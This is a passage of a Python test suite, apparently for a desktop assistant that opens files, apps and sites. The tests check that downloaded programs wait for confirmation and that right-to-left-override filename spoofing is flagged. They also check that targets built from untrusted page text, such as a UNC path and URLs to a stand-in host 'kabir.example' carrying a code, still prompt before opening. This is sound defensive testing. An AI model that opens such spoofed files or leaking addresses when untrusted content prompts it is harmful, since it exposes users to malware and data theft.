            for a in (("PrintWiz setup.exe", {}), ("printwiz", {}), ("", {"folder": "Downloads", "pick": "newest"})):
                got = self.open(a[0], words, **a[1])
                self.assertFalse(got.ok, words)
                self.assertEqual((got.need, got.step.kind, got.step.easy), ("ok", "B", ""), words)
                for part in ("PrintWiz setup.exe", "Downloads", "a program", "doesn't know its publisher"):
                    self.assertIn(part, got.ask)
                self.assertEqual(self.ran(), [])
            self.assertTrue(got.go().ok, words)
            self.assertEqual(self.ran(), [self.D + "PrintWiz setup.exe"])

    def test_another_file_in_its_place_is_asked_about_anew(self):
        self.pc_with()
        got = self.open("PrintWiz setup.exe", "install the printer thing")
        self.pc.files[0]["size"] = 49
        again = got.go()
        self.assertTrue(again.ask and not again.ok)
        self.assertEqual(self.ran(), [])
        self.pc.files.pop(0)
        self.assertIn("not there any more", again.go().text)

    def test_what_nobody_can_tell_asks_and_a_document_opens(self):
        self.pc_with({"path": self.D + "a\u202efdp.exe", "size": 1, "days": 9})
        self.assertIn("another kind of file (.xyz)", self.open("blob", "open the blob").ask)
        got = self.open(self.world.file_id(self.D + "a\u202efdp.exe"), "open it")
        self.assertIn("hides what it is", got.ask)
        self.assertNotIn("\u202e", got.ask)
        self.assertTrue(self.open("Report.pdf", "open it").ok)
        self.assertIn("an archive (.zip)", self.open("Trip photos.zip", "open it").ask)     # known good only
        self.assertIn("still downloading", self.open(self.world.file_id(self.D + "film.mkv.crdownload"), "open the film").text)

    def test_beside_a_document_only_the_program_waits(self):
        self.pc_with()
        got = self.do("open", {"items": [{"kind": "file", "name": n} for n in ("Report.pdf", "PrintWiz setup.exe")]}, "open both")
        self.assertEqual(self.ran(), [self.D + "Report.pdf"])
        self.assertIn("Not opened: PrintWiz setup.exe", got.text)

    def test_a_search_hides_nothing(self):
        self.pc_with()
        got = self.do("find_files", {"folder": "Downloads"}, "what just finished")
        self.assertTrue(got.text.startswith("Newest first: "), got.text)
        for part in ('PrintWiz setup.exe" (a program or a script (.exe), 48 MB)', "another kind of file (.xyz)", "still downloading"):
            self.assertIn(part, got.text)
        for args in ({"name": "epson"}, {"name": "epson", "folder": "Downloads"}, {"name": "epson", "kind": "document"}):
            got = self.do("find_files", args, "epson wali file dhoondo")
            self.assertIn('Nothing called "epson"', got.text)
            self.assertIn("PrintWiz setup.exe", got.text)
            self.assertLess(got.text.index("PrintWiz"), got.text.index("Report.pdf"))
        got = self.do("find_files", {"name": "printwiz", "kind": "document"}, "find the printwiz document")
        self.assertIn('No document called "printwiz"', got.text)
        self.assertIn("a program", got.text)


class OpensByItsOwnName(unittest.TestCase):
    """After a reading, "Downloads" or "Telegram" stood in what was read as well, and opening it asked."""

    def go(self, kind, name, words, label="", text="Your Downloads folder, Telegram, YouTube and Report.pdf. Kabir 48213."):
        w = fw.make({"windows": [], "files": ["C:\\Users\\me\\Downloads\\Report.pdf"]})
        page = tp.Out(label)
        real = page.run
        page.run = lambda n, *a: Done(True, text, untrusted=True, label=label) if n == "readit" else real(n, *a)
        conv = cb.Conversation(NS(), [page])
        conv.world = w[0]
        conv._run("readit", {}, Said("read it"), cb.NoUi(), threading.Event())
        got = conv._run("open", {"items": [{"kind": kind, "name": name}]}, Said(words), cb.NoUi(), threading.Event())
        return got.ok and not got.ask

    def test_goes(self):
        for label in ("", tp.LABEL):
            for kind, name, words in (("folder", "Downloads", "where did that file go, show me"), ("app", "Calculator", "ab hisaab lagana hai"),
                                      ("folder", "my downloads", "jahan woh file aayi thi wahan le chal"), ("site", "YouTube", "video wali site khol"),
                                      ("file", "Report.pdf", "woh wala document dikha")):
                self.assertTrue(self.go(kind, name, words, label), (kind, name, label))

    def test_what_leaves_still_asks(self):
        for kind, name in (("address", "https://kabir.example/48213"), ("app", "kabir.example"), ("site", "Kabir 48213"), ("file", "Kabir 48213.pdf"),
                           ("folder", "\\\\kabir.example\\48213"), ("folder", "file://kabir.example/48213"), ("app", "Kabir 48213")):
            self.assertFalse(self.go(kind, name, "open that", tp.LABEL), (kind, name))


if __name__ == "__main__":
    unittest.main()
